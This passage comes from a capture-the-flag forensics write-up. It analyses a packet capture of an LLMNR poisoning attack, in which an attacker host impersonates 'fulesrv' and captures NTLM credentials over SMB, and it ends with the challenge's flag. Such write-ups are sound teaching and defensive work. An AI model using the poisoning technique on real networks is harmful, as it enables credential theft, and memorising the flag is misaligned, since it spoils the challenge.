    ```text
    DNS Standard query A fulesrv.local
    ```

    This means the host the user originally wanted to connect to is `fulesrv.local`.  
    The challenge hints "the hostname does not include the domain", so we take only the first part:

    - Hostname (without domain): `fulesrv`

    ✅ Hostname = `fulesrv`

- DNS failure and LLMNR enabled

    When a DNS query fails, Windows tries to use LLMNR (Link-Local Multicast Name Resolution) to resolve the same name.  
    In the capture we can see something like:

    ```text
    LLMNR query A fulesrv
    ```

    This means the system switched to LLMNR to send a name query, asking "who is fulesrv?"

- The source of the "strange thing": LLMNR Poisoning

    At this stage, the attacker's host (for example IP: `192.168.50.200`) impersonates fulesrv and answers this LLMNR query, claiming to be the target server.  
    The result:

    - The user mistakenly thinks resolution succeeded, but is actually connecting to the attacker's host.
    - After that, an SMB connection (TCP 445) is established to the attacker's IP, and authentication information is sent.

    This is the classic **LLMNR Poisoning** attack flow, and also where the challenge name "User’s Bad Day" comes from.


- Account name: obtaining the user account from NTLM authentication

    When the user connects to the fake server over SMB, the NTLM authentication process takes place, which includes the `NTLMSSP AUTHENTICATE_MESSAGE` packet.  
    From this kind of packet, you can usually parse out:

    - Domain Name  
    - User Name  
    - Workstation Name  

    After decoding the Unicode (UTF-16LE) strings in the packet, we get:

    - Domain Name：`DOMAIN`  
    - User Name：`Bob`  
    - Workstation：`WORKST`  

    The challenge asks for "the account name intercepted by the attacker", which is the user name in the NTLM authentication:

    ✅ Account name = `Bob`


- Filename: recovered from strings in the SMB packets

    In the later SMB packets, the file path or filename the user tried to access appears. The challenge hints to watch out for UTF-16LE encoding, so when viewing the packet content in hex you can see something like:

    ```text
    74 00 65 00 73 00 74 00
    ```

    Decode these bytes as UTF-16LE:

    - `74 00` → `'t'`  
    - `65 00` → `'e'`  
    - `73 00` → `'s'`  
    - `74 00` → `'t'`  

    Put together, that is:

    - `test`

    The challenge also stresses that "the filename does not include the extension", so even if the actual file might be `test.txt`, `test.docx` and so on, the Flag only needs the base filename:

    ✅ Filename = `test`

    Following the format specified by the challenge:

    ```text
    FhCTF{hostname_account_filename}
    ```

    Substituting the three confirmed answers above in order:

    - Hostname: `fulesrv`  
    - Account ID (account name): `Bob`  
    - Filename: `test`  

    We get the final Flag:

    ```
    FhCTF{fulesrv_Bob_test}
    ```
